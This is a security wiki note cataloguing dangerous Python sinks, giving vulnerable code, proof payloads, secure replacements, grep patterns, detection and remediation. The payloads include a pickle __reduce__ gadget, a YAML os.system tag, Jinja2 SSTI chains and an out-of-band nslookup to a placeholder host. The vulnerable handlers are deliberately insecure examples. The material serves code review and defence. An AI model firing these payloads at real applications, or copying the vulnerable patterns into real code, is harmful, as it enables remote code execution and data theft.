# Python-Sink-Taxonomy

This note catalogues the Python calls that turn untrusted input into code execution — `eval`/`exec`/`compile`, the pickle family, `yaml.load`, `subprocess` with `shell=True`, `os.system`, Jinja2 rendering of user-supplied template text, and the unsafe deserialization hiding inside common data-science and archive libraries — each with its vulnerable form and its safe replacement.

> [!warning] Authorized use only
> Every payload here executes code in the target process. Run them only against applications you own or have written authorization to test, on an isolated instance. Python's dangerous sinks are unusually easy to trigger accidentally, which makes it unusually easy to cause unintended damage on a live system — confirm scope before you send anything.

---

## Overview

Python has no sandbox worth the name. There is no `disable_functions`, no `SecurityManager`; a process that evaluates attacker input evaluates it with the full authority of the interpreter. The sinks are few, stable across versions, and mostly obvious once you know the list — which makes a Python review fast, provided you also check the *defaults* of the libraries the application depends on, because that is where the surprises live.

| Family | Representative sinks | Worst outcome |
| --- | --- | --- |
| Code evaluation | `eval`, `exec`, `compile`, `__import__` | RCE |
| Object deserialization | `pickle.loads`, `dill`, `shelve`, `marshal.loads`, `jsonpickle` | RCE |
| YAML | `yaml.load` with an unsafe Loader, `yaml.unsafe_load`, `yaml.full_load` | RCE |
| Process execution | `os.system`, `os.popen`, `subprocess.*(shell=True)` | Command injection |
| Template rendering | `render_template_string`, `jinja2.Template(user_input)` | SSTI to RCE |
| Archive extraction | `tarfile.extractall`, `shutil.unpack_archive` | Arbitrary file write |
| Path handling | `os.path.join`, `open`, `send_file`, `send_from_directory` | Arbitrary file read/write |
| Data access | `cursor.execute` with `%`/f-string, Django `.extra()`, `RawSQL` | SQL injection |
| XML | `xml.etree`, `xml.dom.minidom`, `xml.sax`, `lxml` with entity resolution | XXE, DoS |
| Network fetch | `requests.get(user_url)`, `urllib.request.urlopen` | SSRF |

Two review habits pay for themselves immediately. First, **read the dependency versions before the code**: `yaml.load`, `tarfile.extractall` and `torch.load` all changed their safe/unsafe default at some point, so the same line of code is a critical finding on one version and unremarkable on another. Second, **treat every "restricted" evaluation as unrestricted**; the sandboxing tricks people write around `eval` do not hold.

---

## How It Works

### Code evaluation

```python
# VULNERABLE — a calculator endpoint that evaluates the expression
@app.route("/calc")
def calc():
    return str(eval(request.args["expr"]))
# ?expr=__import__('os').popen('id').read()
```

The frequent "mitigation" is to strip builtins:

```python
# STILL VULNERABLE — restricted eval is not a sandbox
eval(expr, {"__builtins__": {}}, {})
```

That restriction is escaped by walking the type hierarchy back to something useful, because attribute access is not restricted:

```python
# Escape payload: reach a subclass with a usable __init__.__globals__
().__class__.__base__.__subclasses__()
# then index to a class whose module exposes os/sys and call through __globals__
```

`exec` is the same sink with statements instead of expressions. `compile(source, ...)` produces a code object that must still be executed, so it is a sink only in combination with `exec`/`eval` — but its presence is a reliable marker that user-supplied code is being handled somewhere nearby. `__import__(user_string)` imports and executes arbitrary module top-level code and belongs on the same grep line.

```python
# SECURE — parse a fixed grammar instead of evaluating Python
import ast, operator

_OPS = {ast.Add: operator.add, ast.Sub: operator.sub,
        ast.Mult: operator.mul, ast.Div: operator.truediv}

def safe_eval(expr: str) -> float:
    def walk(node):
        if isinstance(node, ast.Constant) and isinstance(node.value, (int, float)):
            return node.value
        if isinstance(node, ast.BinOp) and type(node.op) in _OPS:
            return _OPS[type(node.op)](walk(node.left), walk(node.right))
        raise ValueError("unsupported expression")
    return walk(ast.parse(expr, mode="eval").body)
```

Note that `ast.literal_eval` is safe for *literals* only and raises on anything else; it is the right answer when the input is meant to be a Python literal, and the wrong answer when the input is meant to be arithmetic.

### Pickle and its relatives

`pickle` is a virtual machine, not a data format. Any object may define `__reduce__`, which the unpickler calls to reconstruct it — with whatever callable and arguments the pickle names.

```python
# VULNERABLE — a "remember me" cookie carrying a pickled object
@app.route("/")
def index():
    blob = request.cookies.get("prefs")
    prefs = pickle.loads(base64.b64decode(blob)) if blob else {}
    return render_template("index.html", prefs=prefs)
```

```python
# Payload construction — this is all a gadget needs
import pickle, base64, os

class Exploit:
    def __reduce__(self):
        return (os.system, ("id > /tmp/pwned",))

print(base64.b64encode(pickle.dumps(Exploit())).decode())
```

There is **no safe way to unpickle untrusted data**. `pickle.Unpickler` subclasses that override `find_class` to allow-list types raise the bar but do not remove the class of bug, and they are routinely bypassed by chaining permitted callables. The correct fix is a data format that cannot describe code:

```python
# SECURE — JSON plus explicit validation, and sign the cookie if it must round-trip
import json
from itsdangerous import URLSafeSerializer, BadSignature

s = URLSafeSerializer(app.secret_key, salt="prefs")
try:
    prefs = s.loads(request.cookies.get("prefs", ""))
except BadSignature:
    prefs = {}
if not isinstance(prefs, dict):
    prefs = {}
```

The same primitive is reached through several libraries that do not have "pickle" in the name: `dill` and `cloudpickle` (pickle with wider coverage), `shelve` (a pickle-backed dictionary — opening an attacker-supplied shelf file is unpickling), `marshal.loads` (undocumented format, version-fragile, still a code-object loader), `jsonpickle` (JSON syntax, pickle semantics — `decode()` reconstructs arbitrary classes), `pandas.read_pickle`, `joblib.load`, `numpy.load` with `allow_pickle=True`, and `torch.load`. Several of these have flipped their default toward safety in recent releases, which is exactly why you check the installed version rather than trusting a habit.

### YAML

```python
# VULNERABLE on PyYAML < 5.1 — yaml.load defaulted to the unsafe full loader
config = yaml.load(request.data)
```

```yaml
# Payload
!!python/object/apply:os.system ["id > /tmp/pwned"]
```

This is **CVE-2017-18342**: "In PyYAML before 5.1, the `yaml.load()` API could execute arbitrary code if used with untrusted data", published 27 June 2018, CVSS v3.1 base 9.8 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`).

The defaults have since moved, and the review must account for that. On the PyYAML installed here (6.0.3, verified) `yaml.load('x: 1')` raises `TypeError: load() missing 1 required positional argument: 'Loader'` — the loader is now mandatory. `yaml.SafeLoader` refuses the payload above with a `ConstructorError` (also verified). What remains dangerous on a current PyYAML is an *explicit* unsafe loader: `yaml.unsafe_load`, `yaml.full_load` on inputs with Python-specific tags, or `Loader=yaml.Loader` / `yaml.UnsafeLoader`.

```python
# SECURE — explicitly safe, on every PyYAML version
config = yaml.safe_load(request.data)          # or yaml.load(data, Loader=yaml.SafeLoader)
```

### Process execution

```python
# VULNERABLE — the shell parses the whole string
os.system(f"ping -c 1 {host}")
subprocess.run(f"ping -c 1 {host}", shell=True)
os.popen("nslookup " + host).read()
# host=8.8.8.8; id     host=$(id)     host=8.8.8.8 && id
```

```python
# SECURE — argument list, no shell, allow-list on the value, -- to end options
import re, subprocess

HOST_RE = re.compile(r"^[A-Za-z0-9.-]{1,253}$")

def ping(host: str) -> str:
    if not HOST_RE.match(host):
        raise ValueError("invalid host")
    proc = subprocess.run(["ping", "-c", "1", "--", host],
                          capture_output=True, text=True, timeout=5, check=False)
    return proc.stdout
```

Three traps that survive the "use a list" advice. `subprocess.run(shlex.split(user_string))` still lets the user choose the *program* and all its arguments — `shlex` quotes nothing, it only tokenises. A list whose first element is `"sh"` or `"bash"` with `-c` is `shell=True` in disguise. And a list with no `--` separator is open to **argument injection** whenever the invoked binary accepts option-like operands. Also note `shell=True` on Windows invokes `cmd.exe`, where the metacharacter set differs (`&`, `|`, `^`) — a filter written for POSIX will not cover it.

### Jinja2 and template rendering

The exploitable pattern is user input becoming part of the *template*, not part of the *context*.

```python
# VULNERABLE — the user's name is compiled as template source
from flask import render_template_string

@app.route("/hello")
def hello():
    return render_template_string("<h1>Hello " + request.args.get("name", "") + "</h1>")
```

```text
{{ 7*7 }}                                   -> 49 confirms evaluation
{{ config.items() }}                        -> Flask config, including SECRET_KEY
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

```python
# SECURE — fixed template file, user data passed as context, autoescaping on
@app.route("/hello")
def hello():
    return render_template("hello.html", name=request.args.get("name", ""))
```

`jinja2.Template(user_string).render()` and `Environment.from_string(user_string)` are the same sink outside Flask. A subtler variant is a user-controlled *template name*: `render_template(request.args["page"] + ".html")` is path traversal into the template loader, which becomes SSTI as soon as any file-write primitive exists. Jinja2's sandboxed environment (`jinja2.sandbox.SandboxedEnvironment`) raises the bar considerably but is a mitigation, not a guarantee — see [[SSTI-Sandbox-Escapes]]. Django's template language deliberately lacks arbitrary attribute calls, so equivalent Django findings are usually information disclosure rather than RCE. [[SSTI-in-Jinja2]] carries the full exploitation path.

### Archive extraction

```python
# VULNERABLE on Python 3.13 and earlier — no filter means fully-trusted extraction
import tarfile
with tarfile.open(uploaded_path) as tf:
    tf.extractall("/srv/uploads")
```

A tar member whose name is `../../etc/cron.d/x`, or an absolute path, or a symlink pointing outside the destination, writes wherever the process can write. The behaviour is version-dependent and the versions are worth getting right in a report. Verified on this host (Python 3.13.14): `tarfile.TarFile.extraction_filter` is `None`. Per the CPython documentation, when `extraction_filter` is `None` the extraction methods use the `data` filter by default *as of Python 3.14* — the docs state "Changed in version 3.14: Set the default extraction filter to `data`, which disallows some dangerous features such as links to absolute paths or paths outside of the destination. Previously, the filter strategy was equivalent to `fully_trusted`." So on 3.13 and earlier, an unfiltered `extractall` is a finding; on 3.14 and later it is safe unless the code explicitly passes `filter="fully_trusted"` or `filter="tar"`.

```python
# SECURE — explicit filter works on every version that has filters, and is self-documenting
with tarfile.open(uploaded_path) as tf:
    tf.extractall("/srv/uploads", filter="data")
```

See [[Archive-Extraction-Attacks]] for the full class, including zip-slip and symlink variants.

### Path handling

```python
# VULNERABLE — os.path.join does not confine anything
path = os.path.join("/srv/files", request.args["name"])
return send_file(path)
```

Two distinct escapes apply. Traversal: `name=../../etc/passwd` produces `/srv/files/../../etc/passwd`, which `open()` resolves happily. And **absolute override**: verified on Python 3.13.14, `os.path.join('/srv/files', '/etc/passwd')` returns `'/etc/passwd'` — a later absolute segment discards everything before it, so no `..` is needed at all.

```python
# SECURE — resolve, then prove containment
from pathlib import Path

BASE = Path("/srv/files").resolve()

def open_user_file(name: str):
    full = (BASE / name).resolve()
    if full != BASE and BASE not in full.parents:
        raise PermissionError("outside base directory")
    return full.open("rb")
```

Flask's `send_from_directory` performs its own safety check and is preferable to hand-rolled joins; `send_file` does not.

### SQL, XML and outbound requests

`cursor.execute("SELECT … WHERE id = %s" % user_id)` and its f-string equivalent are the classic SQL sinks — the fix is the driver's parameter form, `cursor.execute("SELECT … WHERE id = %s", (user_id,))`, where the `%s` is a placeholder and not string formatting. In Django, the ORM is safe but `.extra()`, `RawSQL()` and `.raw()` are not. For XML, the standard-library parsers are vulnerable to entity-expansion denial of service and, with `lxml` configured to resolve entities, to XXE; `defusedxml` is the drop-in answer. For outbound fetches, `requests.get(user_supplied_url)` is the SSRF sink — see [[Server-Side-Request-Forgery]].

---

## Finding It

```bash
# 1. What is installed, and at what version? The version decides the finding.
cat requirements.txt pyproject.toml Pipfile 2>/dev/null
pip freeze 2>/dev/null | grep -iE 'pyyaml|jinja2|flask|django|numpy|pandas|torch|dill|jsonpickle'
python3 -V
```

```bash
# 2. Code evaluation
rg -n --type py '\beval\(|\bexec\(|\bcompile\(|__import__\(|literal_eval'

# 3. Deserialization
rg -n --type py 'pickle|cPickle|dill|cloudpickle|shelve|marshal\.loads|jsonpickle'
rg -n --type py 'read_pickle|joblib\.load|torch\.load|np\.load|numpy\.load|allow_pickle'
rg -n --type py 'yaml\.load\(|unsafe_load|full_load|Loader\s*=\s*yaml\.(Loader|UnsafeLoader|FullLoader)'

# 4. Process execution
rg -n --type py 'os\.system|os\.popen|os\.spawn|subprocess\.|commands\.|shell\s*=\s*True|shlex\.split'

# 5. Templates
rg -n --type py 'render_template_string|Template\(|from_string|Environment\('
rg -n --type py 'render_template\([^"'"'"']'     # template name from a variable

# 6. Files, archives, XML, SSRF
rg -n --type py 'os\.path\.join|open\(|send_file|send_from_directory|shutil\.(copy|move|unpack_archive)'
rg -n --type py 'tarfile|zipfile|extractall|extract\('
rg -n --type py 'xml\.etree|minidom|xml\.sax|lxml|resolve_entities'
rg -n --type py 'requests\.(get|post)\(|urlopen\(|httpx\.'

# 7. SQL
rg -n --type py 'execute\(.*%|execute\(f"|execute\(.*\+|\.extra\(|RawSQL|\.raw\('
```

Then map the routes so you know which sinks are actually reachable, and by whom:

```bash
rg -n --type py '@app\.route|@bp\.route|@router\.(get|post|put|delete)|path\(|re_path\(|url\(' \
  | rg -v '/static'
rg -n --type py '@login_required|permission_required|IsAuthenticated|@requires_auth|check_password'
```

Two Python-specific mapping notes. Decorator **order** matters: a `@login_required` placed below `@app.route` still applies, but a home-grown decorator that forgets `functools.wraps` or returns the wrong callable can silently do nothing — read the decorator's body, do not trust its name. And Django's middleware list in `settings.py` is ordered; an authentication middleware appended after a view-serving middleware may not run as expected. `settings.py` is also where you find `DEBUG = True`, a committed `SECRET_KEY`, and `ALLOWED_HOSTS = ['*']`, each of which is a finding on its own.

Triage as always: sinks whose arguments are literals are not findings. Trace the rest with [[Source-to-Sink-Taint-Tracing]].

---

## Exploitation

A representative chain against a Flask application:

1. **Find the source.** A `/profile` endpoint accepts a `theme` query parameter and stores it in the session.
2. **Find the sink.** The profile template is selected with `render_template_string` built from that value, to support "custom themes".
3. **Confirm evaluation.** Submit `{{7*7}}` and look for `49` in the response. This is non-destructive and is the correct first proof.
4. **Escalate to disclosure.** `{{ config.items() }}` returns Flask's configuration, including `SECRET_KEY` — which independently allows forging signed session cookies and is often a stronger finding than the RCE for report purposes.
5. **Prove execution out of band.** Rather than dropping a shell, trigger a DNS lookup to a collaborator host so the proof is recorded server-side but changes nothing: `{{ cycler.__init__.__globals__.os.popen('nslookup <id>.oast.example').read() }}`. See [[Burp-Collaborator]].
6. **Script it.** The deliverable is one parameterised, idempotent script that runs unauthenticated to proof-of-execution against a freshly reset instance.

The pickle variant of the same chain replaces steps 2–5: locate a cookie or upload that is unpickled, build a `__reduce__` gadget returning `(os.system, ("<benign command>",))`, and confirm out of band. Keep the command benign until the client has agreed to a fuller demonstration.

---

## Impact

| Sink | Typical impact | Severity driver |
| --- | --- | --- |
| `eval` / `exec` / `__import__` on input | RCE as the application user | Reachability without authentication |
| `pickle.loads` and relatives | RCE | Whether the blob crosses a trust boundary (cookie, upload, queue) |
| `yaml.load` with an unsafe loader | RCE | PyYAML version and explicit loader choice |
| `os.system` / `shell=True` | Command injection | Whether the value is filtered at all |
| Argument injection into a list-form `subprocess` | Depends on the binary — often file write or RCE | Presence of `--` and of option-accepting operands |
| `render_template_string` on input | SSTI to RCE, plus `SECRET_KEY` disclosure | Sandboxed environment in use or not |
| `tarfile.extractall` unfiltered | Arbitrary file write, then RCE via a written cron or startup file | Python version; process write permissions |
| `os.path.join` with user segment | Arbitrary file read; write where the sink writes | Absolute-override as well as traversal |
| String-formatted `cursor.execute` | SQL injection | Database account privileges |
| Standard-library XML on input | XXE, entity-expansion DoS | Parser and `lxml` configuration |
| `requests.get(user_url)` | SSRF, cloud metadata access | Network position of the host |

---

## Detection

- **Unexpected child processes.** A Python web worker (`gunicorn`, `uwsgi`, `uvicorn`) that never legitimately shells out should never be the parent of `sh`, `bash` or `nslookup`. An auditd or eBPF rule on `execve` with a Python parent is high-signal and low-noise, and it catches every sink family at once because most chains end there.
- **Audit hooks.** CPython's runtime audit hooks (`sys.addaudithook`, PEP 578) fire named events for exactly these operations — among them `exec`, `compile`, `pickle.find_class`, `os.system`, `subprocess.Popen`, `open` and `urllib.Request`. A small hook that logs `pickle.find_class` and `exec` in production turns an invisible exploitation attempt into a log line, and costs almost nothing.
- **Template-error telemetry.** SSTI probing produces a distinctive burst of `TemplateSyntaxError` and `UndefinedError` exceptions. Ship template exceptions to the error tracker with the offending string attached.
- **Request-shape rules.** `{{`, `{%`, `!!python/`, and base64 blobs that decode to pickle opcodes (`\x80\x04` prefix, `c__builtin__` / `cos\nsystem`) are almost never legitimate request content. Log them at the edge; alerting is more useful than blocking.
- **Filesystem canaries.** Arbitrary-write chains overwhelmingly target the same few places — `~/.ssh/authorized_keys`, `/etc/cron.d/`, the application's own `.py` files, and any WSGI entry point. File-integrity monitoring on those paths detects the archive-extraction and path-traversal families directly.
- **Dependency telemetry.** `pip-audit` or an equivalent SCA step in CI catches the library-level instances (PyYAML below 5.1, vulnerable Jinja2 or Django releases) with no code reading at all — see [[Dependency-and-SCA-Review]].
- **Configuration alerts.** `DEBUG = True` reaching production is both a disclosure finding and, with the Werkzeug debugger console enabled, a direct RCE path; alert on it at deploy time.

---

## Remediation

- **Remove `eval`/`exec` from request-handling code.** Parse a fixed grammar with `ast`, or use `ast.literal_eval` where the input really is a literal. There is no safe way to restrict `eval`.
- **Never unpickle untrusted data.** Use JSON with schema validation; where a blob must round-trip through the client, sign it (`itsdangerous`, or an HMAC you verify before parsing) and still validate the parsed structure. A `find_class` allow-list is a mitigation to report, not a fix.
- **Always name a safe loader.** `yaml.safe_load`, or `yaml.load(data, Loader=yaml.SafeLoader)`. Pin PyYAML at 5.1 or later so the loader argument is mandatory.
- **Never build a shell string.** Argument lists, `shell=False`, a `--` separator, a hard-coded program path, and an allow-list regex on every user-derived element. Set a `timeout`.
- **Keep templates static.** Render template *files* that ship with the application and pass user data as context; never take the template text or the template name from a request. Leave autoescaping on; add `SandboxedEnvironment` only as defence in depth.
- **Extract archives with a filter.** `filter="data"` explicitly, on every version. Validate member names and sizes before extraction, and extract into a fresh directory the web server cannot execute from.
- **Confine paths by proof.** `Path.resolve()` then a containment check, or `send_from_directory`. Reject absolute paths explicitly, since `os.path.join` silently honours them.
- **Parameterise every query.** Driver placeholders, ORM query methods; treat `.extra()`, `RawSQL` and `.raw()` as review-required.
- **Parse XML with `defusedxml`,** and disable entity resolution in `lxml`.
- **Allow-list outbound URLs** by scheme, host and resolved IP, re-resolving after redirect, to close the SSRF sinks.
- **Ship a hardened configuration.** `DEBUG = False`, a `SECRET_KEY` from the environment rather than the repository, explicit `ALLOWED_HOSTS`, and a non-root process with restricted egress and a read-only application directory.

---

## References

- [Python documentation — `pickle` (security warning)](https://docs.python.org/3/library/pickle.html)
- [Python documentation — `tarfile` extraction filters](https://docs.python.org/3/library/tarfile.html#extraction-filters)
- [Python documentation — `subprocess` (security considerations)](https://docs.python.org/3/library/subprocess.html#security-considerations)
- [Python documentation — `os.path.join`](https://docs.python.org/3/library/os.path.html#os.path.join)
- [PEP 578 — Python runtime audit hooks](https://peps.python.org/pep-0578/)
- [NVD — CVE-2017-18342 (PyYAML `yaml.load` arbitrary code execution)](https://nvd.nist.gov/vuln/detail/CVE-2017-18342)
- [PyYAML documentation](https://pyyaml.org/wiki/PyYAMLDocumentation)
- [Jinja2 documentation — sandbox](https://jinja.palletsprojects.com/en/stable/sandbox/)
- [Flask documentation — security considerations](https://flask.palletsprojects.com/en/stable/web-security/)
- [defusedxml — project documentation](https://github.com/tiran/defusedxml)

---

## Related

- [[Source-Code-Review-Methodology]] — the review workflow this taxonomy plugs into.
- [[Source-to-Sink-Taint-Tracing]] — proving that request data reaches one of these sinks.
- [[PHP-Sink-Taxonomy]] — the equivalent sink list for PHP codebases.
- [[Java-Sink-Taxonomy]] — the equivalent sink list for JVM codebases.
- [[Node-JS-Sink-Taxonomy]] — the equivalent sink list for Node.js codebases.
- [[DotNet-Sink-Taxonomy]] — the equivalent sink list for .NET codebases.
- [[Framework-Specific-Review]] — how Django and Flask reviews differ from Laravel, Spring and ASP.NET.
- [[SSTI-in-Jinja2]] — full exploitation of the `render_template_string` sink.
- [[SSTI-Sandbox-Escapes]] — why `SandboxedEnvironment` is a mitigation rather than a boundary.
- [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] — the vulnerability class behind pickle and unsafe YAML.
- [[OS-Command-Injection]] — the black-box view of the `subprocess` family.
- [[Archive-Extraction-Attacks]] — zip-slip and tar symlink attacks reached through `extractall`.
- [[Server-Side-Request-Forgery]] — exploiting the outbound-fetch sinks.
- [[Burp-Collaborator]] — the out-of-band channel that proves execution benignly.
- [[Dependency-and-SCA-Review]] — catching vulnerable PyPI packages without reading code.
